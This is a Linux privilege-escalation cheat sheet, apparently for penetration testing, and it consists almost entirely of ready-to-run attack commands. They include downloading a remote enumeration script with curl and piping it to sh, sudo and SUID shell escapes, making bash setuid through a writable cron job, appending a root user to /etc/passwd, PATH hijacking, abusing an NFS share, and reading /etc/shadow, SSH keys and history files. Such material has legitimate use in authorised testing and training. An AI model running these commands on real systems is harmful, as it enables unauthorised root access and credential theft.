# Privilege Escalation — Linux

## Automated Enumeration

```bash
# LinPEAS (fastest, most comprehensive)
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# LinEnum
./LinEnum.sh -s -k keyword -r report -e /tmp/ -t

# Linux Smart Enumeration
./lse.sh -l 1   # level 1 (basic)
./lse.sh -l 2   # level 2 (detailed)
```

---

## Sudo

```bash
# Check sudo permissions
sudo -l

# GTFOBins — if a binary is listed, check https://gtfobins.github.io
sudo vim -c ':!/bin/bash'
sudo python3 -c 'import os; os.system("/bin/bash")'
sudo find / -exec /bin/bash \;
sudo awk 'BEGIN {system("/bin/bash")}'
```

---

## SUID / SGID Binaries

```bash
# Find SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Find SGID binaries
find / -perm -2000 -type f 2>/dev/null

# Common SUID exploits (check GTFOBins for each)
# bash, cp, find, nmap, vim, python, perl, ruby, gcc, tar, zip
/bin/bash -p    # if bash has SUID
```

---

## Capabilities

```bash
# List capabilities
getcap -r / 2>/dev/null

# Exploit python with cap_setuid
/usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# Exploit perl with cap_setuid
/usr/bin/perl -e 'use POSIX (setuid); setuid(0); exec "/bin/bash";'
```

---

## Cron Jobs

```bash
# View cron jobs
cat /etc/crontab
ls -la /etc/cron.*
crontab -l

# Watch for running processes (spot cron)
watch -n 1 "ps aux | grep -v grep"
# Or use pspy:
./pspy64

# If a cron script is world-writable:
echo "chmod +s /bin/bash" >> /path/to/cron/script.sh
# Wait for cron to run, then:
/bin/bash -p
```

---

## Writable /etc/passwd

```bash
# Generate password hash
openssl passwd -1 -salt hacker password123

# Append new root user
echo 'hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:root:/root:/bin/bash' >> /etc/passwd

# Login
su hacker
```

---

## Weak File Permissions

```bash
# World-writable files
find / -writable -type f 2>/dev/null | grep -v proc

# Check /etc/shadow readable?
cat /etc/shadow

# SSH keys
find / -name "id_rsa" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null
```

---

## Path Hijacking

```bash
# Find binaries called without full path in scripts
strings /usr/local/bin/suid-binary

# If it calls "service" without full path:
cd /tmp
echo '#!/bin/bash\n/bin/bash -p' > service
chmod +x service
export PATH=/tmp:$PATH
/usr/local/bin/suid-binary
```

---

## NFS Misconfiguration

```bash
# Check NFS shares (no_root_squash = vulnerable)
cat /etc/exports
showmount -e <target>

# Mount and exploit
mount -o rw,vers=2 <target>:/share /mnt/nfs
cp /bin/bash /mnt/nfs/bash
chmod +s /mnt/nfs/bash
/mnt/nfs/bash -p
```

---

## Kernel Exploits

```bash
# Check kernel version
uname -a
cat /etc/issue
cat /etc/*-release

# Search exploits
searchsploit linux kernel <version>

# Common: DirtyPipe (5.8-5.16), DirtyCow (2.6.22-3.9)
```

---

## Useful One-Liners

```bash
# All interesting SUID
find / -perm -u=s -type f 2>/dev/null

# Writeable directories
find / -writable -type d 2>/dev/null

# Config files with passwords
grep -r "password" /etc/ 2>/dev/null
grep -r "password" /var/www/ 2>/dev/null

# History files
cat ~/.bash_history
cat ~/.nano_history
cat ~/.mysql_history
```
